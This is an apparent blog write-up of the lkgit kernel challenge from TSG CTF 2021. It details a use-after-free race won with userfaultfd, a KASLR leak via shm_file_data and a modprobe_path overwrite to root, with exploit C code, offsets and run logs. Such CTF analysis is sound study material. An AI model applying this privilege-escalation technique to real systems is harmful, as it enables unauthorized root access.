---
title: lkgit - TSG CTF 2021
source: https://kiperz.dev/kernel/lkgit/
source_host: kiperz.dev
clip_date: 2026-12-30T20:18:50+08:00
trace_id: f2b9fc38-0bff-4133-aa84-4ee19ef24b13
content_hash: 7529797215374705f314d092ec41b8aeb272fa9333217641642ab6fddf735605
status: synced
tags:
  - 内核
  - CTF
series: null
feed_source: kiperZ·Android/内核
ai_summary: lkgit 缺少锁，导致 kmalloc-32 对象出现 UAF；利用 userfaultfd 两次赢得竞态：先泄露内核基址，再修改 modprobe_path 提权并读取 flag。
ai_summary_style: key-points:weak
images_status:
  total: 5
  succeeded: 5
  failed_urls: []
notion_page_id: 44675244-d011-8182-b5ab-ee1746dbcc2e
ioc: null
---

> 💡 **AI 总结（key-points:weak）**
>
> lkgit 缺少锁，导致 kmalloc-32 对象出现 UAF；利用 userfaultfd 两次赢得竞态：先泄露内核基址，再修改 modprobe_path 提权并读取 flag。
> 
> - **漏洞本质：** `save_object()` 在重复保存同一 hash 时会 `kfree` 旧的 `hash_object`，但 `GET_OBJECT`/`AMEND_MESSAGE` 先取得对象指针，随后跨用户态拷贝继续使用；该模块没有锁也没有引用计数，因此形成 UAF。
> - **确定性竞态：** 将 `log_object` 跨页放置，让 `message` 正好落在 `userfaultfd` 监视的缺页页上；内核访问该字段时阻塞，处理线程即可利用窗口释放并重新占用同一 slab。
> - **阶段一泄露：** `GET_OBJECT` 阻塞时释放 `P`，用同属 kmalloc-32 的 `shm_file_data` 重新占用；后续 hash 拷贝不跟随对象内指针，直接带出偏移 `0x08` 的 `ns` 指针，减去 `0xd6e800` 得到 KASLR 内核基址。
> - **阶段二写：** `AMEND_MESSAGE` 阻塞时释放 `P2`，再保存文件；由于 `message_buf` 先于 `hash_object` 分配而占得槽位，其 `+0x18` 被放入 `modprobe_path` 地址，`copy_from_user` 的页内容成为写入数据 `/tmp/x\0...`。
> - **提权链：** `trigger_modprobe()` 运行未知格式的可执行文件，内核调用 `request_module()`，以 root 执行 `/tmp/x` 脚本，将 `/home/user/flag` 复制出来并修改权限。
> - **验证与限制：** 目标为 5.10.25 单 CPU、允许非特权 `userfaultfd`；两次重占仅由泄露值和写入效果推断，未跟踪分配器；本地三次启动均成功，真实 flag 在 pwn.college 实例取得。

## Introduction

lkgit is a Linux kernel challenge from TSG CTF 2021. pwn.college hosts it too, and that is where I solved it. The module is a toy “git in the kernel”. It stores small files under a hash of their content, returns them on request, and lets you amend the message attached to one. The goal is to read a root-owned flag from a uid 1000 shell.

The bug is a missing lock. Saving a file whose hash already exists frees the old object. Nothing stops another thread from being partway through an ioctl on that same object. `userfaultfd` makes that race deterministic. The exploit wins it twice: once to leak the kernel base, and once to write `modprobe_path`.

The claims below come from the module source, the shipped `lkgit.ko`, the challenge `vmlinux`, and runs of the exploit. Some runs were in a local VM. Others were on pwn.college’s hosted instance of the challenge, where I captured the flag. Where something is only reasoned from the source and not observed, the text says so.

## The target

| Property | Value | Why it matters |
| --- | --- | --- |
| Kernel | `5.10.25`, x86_64, gcc 9.3.0 (Buildroot) | Banner in the extracted `vmlinux`. |
| Module | `lkgit.ko`, source provided, `/dev/lkgit` mode 0666 | Any user can issue the ioctls. |
| CPUs | one (no `-smp`), and a `vermagic` without `SMP` | Both threads share the same slab freelist, so no CPU pinning is needed. |
| KASLR | on (`kaslr`) | A leak is needed before the write. |
| SMEP, SMAP | on (`-cpu kvm64,smep,smap`) | No effect here, the exploit is data only. |
| KPTI | not set explicitly on the command line | I make no claim about its state. The exploit does not depend on it. |
| SLUB freelist | hardened: `kmem_cache_alloc_trace` XORs the next pointer with a per-cache secret and its byte-swapped address | No effect here, no freelist pointer is forged. |
| `userfaultfd` | `unprivileged_userfaultfd` is initialised to 1 | uid 1000 can block a kernel access on a page fault. |
| Panic policy | `oops=panic panic=1` | A bad dereference in kernel mode costs the whole VM. |
| Flag | `/home/user/flag`, mode 0400, owned by root | The shell runs as `user`, uid 1000. |

The init script also sets `kptr_restrict` to 2 and `dmesg_restrict` to 1. Neither `/proc` nor the kernel log gives out a free address.

## The module

Two structures are shared with userland:

```c
typedef struct {
  char hash[HASH_SIZE];         /* 0x00, 0x10 bytes */
  char *content;                /* 0x10 */
  char *message;                /* 0x18 */
} hash_object;                  /* 0x20 -> kmalloc-32 */

typedef struct {
  char hash[HASH_SIZE];         /* 0x00, 0x10 bytes */
  char content[FILE_MAXSZ];     /* 0x10, 0x40 bytes */
  char message[MESSAGE_MAXSZ];  /* 0x50, 0x20 bytes */
} log_object;                   /* 0x70 */
```

The driver exposes three ioctls:

| cmd | name | what it does |
| --- | --- | --- |
| `0xdead0001` | HASH_OBJECT | copy content and message in, hash the content, store a `hash_object` in `objects[]` |
| `0xdead0004` | GET_OBJECT | look up a hash, copy content, message and hash back to a `log_object` |
| `0xdead0003` | AMEND_MESSAGE | look up a hash, replace the message of that object |

The hash is an XOR over each group of four content bytes, which makes collisions trivial to produce. The exploit does not need a crafted collision at all. It just saves the same content again. Its reference file is 0x40 bytes of `'a'`, and that hashes to sixteen zero bytes.

## The bug

`save_object()` has a branch for a hash that is already present:

```c
static long save_object(hash_object *obj) {
	int ix;
	int dup_ix;
	// first, find conflict of hash
	if((dup_ix = find_by_hash(obj->hash)) != -1) {
		kfree(objects[dup_ix]);
		objects[dup_ix] = NULL;
	}
	...
```

The slot in `objects[]` is cleared, so the array itself holds no dangling pointer. The trouble is every other pointer to the object. The module has no lock and no reference count. Both `lkgit_get_object()` and `lkgit_amend_message()` do this:

```c
target = objects[target_ix];
```

They read the pointer once and hold onto it, on the stack or in a register, across several user copies. If a second thread saves a file with the same hash inside that window, `target` points to a freed kmalloc-32 object. The first thread keeps using it anyway.

![Thread A blocks mid-ioctl holding target = P; thread B frees P by reseeding the same hash and reoccupies it before thread A resumes](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/e23e39197a35cf41.svg)

Only the `hash_object` itself is freed. Its `content` and `message` buffers are leaked.

## Stopping the kernel in the window

Two user copies are only a few instructions apart, which is a narrow window. A user copy can fault, though. With `userfaultfd`, a userland thread decides when that fault gets resolved.

`setup_uffd()` maps two pages. Page 0 is touched, so it is present. Page 1 is left untouched and registered in `UFFDIO_REGISTER_MODE_MISSING`. The ioctl argument is then placed across the boundary:

```c
log_object *reqptr = (log_object *) (map + page_size - 0x50);
```

`0x50` is the offset of `message` in `log_object`. `hash` and `content` fill the last 0x50 bytes of page 0, and `message` starts on the first byte of page 1. The exploit never touches `reqptr->message` itself. The first access comes from the kernel, inside `copy_to_user` or `copy_from_user`, after `target` has been read. That thread sleeps until the handler thread issues `UFFDIO_COPY`.

![log\_object straddles two pages so only message lands on the userfaultfd-watched page; the kernel’s own field access is what faults, not a userspace touch](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9b05b45e62ef4cbd.svg)

Two different fields are called `message` here. They must not be confused:

-   `reqptr->message` belongs to a `log_object`. It is an inline array in **our own userland mapping**. It is where the fault happens.
-   `target->message` belongs to a `hash_object`. It is a **kernel pointer**, stored in a kmalloc-32 object, to a separately allocated kernel buffer. It is what the race corrupts.

The fault always lands on our page. The object that gets freed and reclaimed is always the kernel’s. Two allocations live in two address spaces, and only the field name is shared. The watched page acts as a brake. It is not the thing being corrupted.

In both phases the handler does the same three things. It calls `seed_object()` to free the object `target` points to, allocates something of the same size over it, and then resolves the fault. Only the second step differs between the two phases.

## Phase 1: leaking the kernel base

The leak goes through `lkgit_get_object()`:

```c
target = objects[target_ix];
if (copy_to_user(req->content, target->content, FILE_MAXSZ))
	goto end;

// validity check of hash
get_hash(target->content, hash_other);
if (memcmp(hash, hash_other, HASH_SIZE) != 0)
	goto end;

if (copy_to_user(req->message, target->message, MESSAGE_MAXSZ))   /* blocks here */
	goto end;
if (copy_to_user(req->hash, target->hash, HASH_SIZE))             /* the leak */
	goto end;
```

The content copy lands on page 0 and succeeds. The hash check runs before the fault, on the intact object, so it passes. The message copy then blocks on page 1. Call the object `P`.

While the kernel sleeps, the handler saves the reference file again, which frees `P`, then creates and attaches one System V shared memory segment:

```c
seed_object();

void *spray[1];
spray_shm_file_data(spray, 1);     /* shmget(IPC_PRIVATE, 0x1000, ...) + shmat() */
```

`shmat()` allocates a `struct shm_file_data`. In `do_shmat` in this `vmlinux`, that is a 0x20-byte `kmem_cache_alloc_trace` call, so it comes from the same cache as `hash_object`. The structure, with offsets checked against the stores in `do_shmat` and `shm_mmap` (which fills `vm_ops`), is:

| Offset | `hash_object` | `shm_file_data` |
| --- | --- | --- |
| `0x00` | `hash[0..7]` | `int id`, then padding |
| `0x08` | `hash[8..15]` | `struct ipc_namespace *ns` |
| `0x10` | `content` | `struct file *file` |
| `0x18` | `message` | `const struct vm_operations_struct *vm_ops` |

One allocation is enough in practice. My guess is that `P` is the last kmalloc-32 object freed, SLUB hands freed objects back in LIFO order, and there is only one CPU.

![hash\_object’s three fields overlaid on a reclaimed shm\_file\_data: byte 0x08 holds a genuine ns pointer, read raw and returned as the leak](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2e70efb43d177d16.svg)

Once the page is resolved, two copies are still pending, and they treat `P` differently.

The message copy **dereferences** `P + 0x18`. It reads 0x20 bytes from wherever `vm_ops` points and writes them into our page. The exploit never looks at those bytes, but the copy still has to succeed: if it failed, the function would bail out before the next line. A reclaiming object with junk at `0x18` would not work, even though the value itself is not needed.

The hash copy **does not dereference** anything stored in `P`. It copies the first 0x10 bytes of the object as they are, so `req->hash + 8` receives the raw `ns` pointer:

```c
kbase = *(u64 *) (reqptr->hash + 0x08);
kbase -= 0xd6e800;
```

The process is in the initial IPC namespace, so `ns` is `&init_ipc_ns`, a global in the kernel’s `.data`. I found the constant empirically, by subtracting the base shown in the debugger from the leaked pointer. The `vmlinux` agrees with it: the symbol is not in the recovered table, but the word at `0xffffffff81d6e800` is 1, which fits a static reference count, and the IPC sysctl code subtracts that address from table pointers, as `ipc/ipc_sysctl.c` does with `&init_ipc_ns`. The constant is only valid for this build.

## Phase 2: writing modprobe_path

The write goes through `lkgit_amend_message()`:

```c
target = objects[target_ix];
// save message temporarily
if (copy_from_user(buf, reqptr->message, MESSAGE_MAXSZ))   /* blocks here */
	goto end;
// return old information of object
ret = lkgit_get_object(reqptr);
// amend message
memcpy(target->message, buf, MESSAGE_MAXSZ);
```

`do_write()` sets up a second mapping with its own `userfaultfd` and the same straddle. The kernel blocks while it fills `buf`, and at that point the thread already holds `target`. I will call this object `P2`.

The nested `lkgit_get_object()` does not save the module here. It looks the hash up again and gets its own `target`, which is the fresh object the handler has just saved. It works on that one and returns. Nothing looks up the outer `target` again, so the `memcpy` writes through the stale pointer.

### Reclaiming with a message buffer

This time `P2` has to hold a chosen value at `+0x18`. The module supplies the allocation itself. Each call to `lkgit_hash_object()` makes three, in this order:

```c
char *content_buf = kzalloc(FILE_MAXSZ, GFP_KERNEL);            /* 0x40 */
char *message_buf = kzalloc(MESSAGE_MAXSZ, GFP_KERNEL);         /* 0x20 */
hash_object *req = kzalloc(sizeof(hash_object), GFP_KERNEL);    /* 0x20 */
```

Two of these are kmalloc-32. The disassembly of `lkgit.ko` keeps the source order, so the sizes come out as 0x40, 0x20, 0x20. The first 0x20-byte allocation after the free is `message_buf`, not the `hash_object`. The difference matters. `message_buf` is filled with 0x20 bytes taken straight from the caller, whereas the `hash_object` holds a computed hash and two kernel pointers.

The handler frees `P2`, then saves a file whose message is a fake `hash_object`:

```c
seed_object();

u64 mp = kbase + MODPROBE_OFF;             /* 0xc3cb20 */
memset(message, 0x0, MESSAGE_MAXSZ);
memcpy(message + 0x18, &mp, 8);

save_file(content, message, hash);
```

The order inside `seed_object()` also helps. Its own allocations happen before `save_object()` calls `kfree()`, so they cannot take the slot back. When it returns, `P2` should be at the head of the freelist, and `message_buf` is presumed to take it. I did not trace that allocation. The write landing on `modprobe_path` is consistent with it, though. From the point of view of the blocked thread, `target->message` now points at `modprobe_path`.

`MODPROBE_OFF` can be checked statically. The string `/sbin/modprobe` sits at `0xffffffff81c3cb20` in the `vmlinux`, and `__request_module` references that address.

### Choosing what is written

The address comes from the reclaimed object. The data comes from the page used to resolve the fault:

```c
memset(src, 'Z', page_size);
memcpy(src, "/tmp/x\x00", 7);
```

Both phases use the same buffer, but its contents only matter in one of them. In phase 1 the blocked access is a `copy_to_user`. The kernel overwrites the start of our page, so whatever the page held before is irrelevant. In phase 2 the blocked access is a `copy_from_user`. The kernel reads our page, and those bytes become `buf`.

![copy\_to\_user writes into our page (its prior content is irrelevant); copy\_from\_user reads it (its content becomes buf): the leak ignores the fill byte, the write depends on it](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6ca27ac436c243ee.svg)

The final `memcpy` therefore runs as `memcpy(modprobe_path, "/tmp/x\0ZZZ...", 0x20)`. The NUL terminates the string, and the `'Z'` bytes after it are ignored.

## From modprobe_path to root

The script the kernel will eventually run is written first. `write_payload()` creates it before the races start:

```bash
#!/bin/sh
cp /home/user/flag /tmp/flag
chmod 777 /tmp/flag
```

Once the races are done, `trigger_modprobe()` writes four `0xff` bytes to an executable file and runs it. No binary format handler recognizes those bytes. In `bprm_execve`, the first bytes are not printable, so the kernel calls `request_module("binfmt-%04x", ...)` to look for a handler. `__request_module` hands `modprobe_path` to the usermode helper API, which starts that program as root. At that point `modprobe_path` points to `/tmp/x`.

The `execve` in the child still fails. That is expected. The script has already run by then.

![The full chain: two races share one primitive: reclaim with a real kernel object to leak kbase, then with a controlled message\_buf to write modprobe\_path, then trigger call\_usermodehelper as root](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/34f00406ba9dc968.svg)

## The exploit

Both phases run inside the handler. Error handling and debug output are left out:

```c
static void *handler(void *arg)
{
    int uffd = *(int *)arg;
    struct uffd_msg msg;

    read(uffd, &msg, sizeof msg);          /* the kernel is now blocked */

    if (stage == 0)
    {
        seed_object();                     /* kfree(P) */

        void *spray[1];
        spray_shm_file_data(spray, 1);     /* shm_file_data over P */

        stage = 1;
    }
    else
    {
        seed_object();                     /* kfree(P2) */

        char content[FILE_MAXSZ];
        char message[MESSAGE_MAXSZ];
        char hash[HASH_SIZE];
        u64 mp = kbase + MODPROBE_OFF;
        memset(message, 0x0, MESSAGE_MAXSZ);
        memcpy(message + 0x18, &mp, 8);

        save_file(content, message, hash); /* message_buf over P2 */
    }

    char *src = mmap(NULL, page_size, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    memset(src, 'Z', page_size);
    memcpy(src, "/tmp/x\x00", 7);

    struct uffdio_copy copy = {
        .dst = msg.arg.pagefault.address
               & ~((unsigned long long)page_size - 1),
        .src = (unsigned long)src,
        .len = page_size,
    };
    ioctl(uffd, UFFDIO_COPY, &copy);       /* the kernel resumes */

    munmap(src, page_size);
    return NULL;
}
```

`leak()` and `do_write()` are almost identical. Each one sets up a mapping, starts the handler thread, and issues one ioctl that blocks:

```c
log_object *reqptr = (log_object *) (map + page_size - 0x50);
memcpy(reqptr->hash, &g_hash, sizeof(g_hash));
memset(reqptr->content, 0x01, FILE_MAXSZ);

get_object(reqptr);        /* leak()     */
amend_message(reqptr);     /* do_write() */
```

`main()` runs the chain in this order:

```c
open_device();
page_size = sysconf(_SC_PAGESIZE);

write_payload();
leak();
do_write();
trigger_modprobe();
```

## Run evidence

### Checking the two primitives

I checked two intermediate values on separate boots, before running the full chain to the end.

-   **The leak.** The raw pointer read from `reqptr->hash + 8` was `0xffffffff99d6e800`. Subtracting `0xd6e800` leaves `0xffffffff99000000`. That address is 2 MB aligned, which is what a kernel base has to be.
-   **The write.** After phase 2, `pwndbg` finds the payload path in kernel memory:

```fallback
pwndbg> search  /tmp/x stack
Searching for byte: b'/tmp/x'
kernel [.bss] [stack] 0xffffffffac23cb20 0x5a00782f706d742f /* '/tmp/x' */
pwndbg> x/s 0xffffffffac23cb20
0xffffffffac23cb20:     "/tmp/x"
```

Subtracting `MODPROBE_OFF` (`0xc3cb20`) from that address gives `0xffffffffab600000`, also 2 MB aligned. The quadword shows how the resolved page is laid out: `/tmp/x`, then the NUL, then the first `'Z'` (`0x5a`).

### Local run

This is a full run in the local VM, started from the uid 1000 shell. The hash dumps and the dates in the listing are cut.

```fallback
/ $ id
uid=1000(user) gid=1000 groups=1000
/ $ cat /home/user/flag
cat: can't open '/home/user/flag': Permission denied
/ $ /exploit
[*] Kernel base = 0xffffffff9d000000
[*] Modprobe = 0xffffffff9dc3cb20
/ $ ls -l /tmp
-rwxrwxrwx    1 root     root            26 flag
-rwxr-xr-x    1 user     1000             4 trigger
-rwxr-xr-x    1 user     1000            59 x
```

`/tmp/flag` is owned by root, so the script ran as root. Three consecutive local boots gave three different kernel bases, and `/tmp/flag` was readable on each one, with no panic.

The 26 bytes in that file are not a real flag. The `rootfs.cpio` in the local repo (`initramfs/flag` once unpacked) holds only a placeholder for offline testing.

### The flag

The real exploitation and flag capture happened on pwn.college’s live dojo instance of this same challenge. That instance has a real flag in place of the placeholder.

```fallback
/ $ cat /tmp/flag
pwn.college{...}
/ $
```

## Limits

-   The two reclaims are inferred from their effects. I did not trace the allocator to confirm that `shm_file_data` lands on `P`, or that `message_buf` lands on `P2`. The leaked value and the write to `modprobe_path` are what those reclaims predict.
-   The identity of the object behind `vm_ops` was not checked, because the exploit discards what is read through it.
-   Three local boots do not measure reliability. The reclaims rely on nothing else taking the kmalloc-32 slot between the free and the allocation.
-   `exploit.c` has a bug: in phase 2 the handler declares `char content[FILE_MAXSZ]` and passes it to `save_file()` without ever filling it. The saved content, and so its hash, depends on what is on the stack. So far it has caused no failure, since the reclaim only relies on `message`. Filling it with a fixed value would be cleaner.
-   The approach needs unprivileged `userfaultfd` that also catches kernel faults. This 5.10.25 build allows it. Later upstream kernels restrict it by default, which I did not test here.

## Wrap-up

-   The bug is a missing lock, not a missing `= NULL`. `save_object()` clears its array slot correctly, and it still frees an object that another thread is using.
-   A user copy is a point where the kernel can sleep. Any pointer read before it and used after it needs a lock or a reference.
-   Placing a structure across two pages decides which field faults. Everything before `message` goes through, and the kernel stops exactly there.
-   The same use-after-free gives two primitives, depending on what reclaims the slot. A real kernel object gives a leak, and a user-filled buffer gives a write.
-   Allocation order matters. In the source, `message_buf` comes before `hash_object`, so it is the one that gets the freed slot.
-   SMEP, SMAP and the hardened freelist never come into play. No kernel code pointer is hijacked and no freelist pointer is forged.
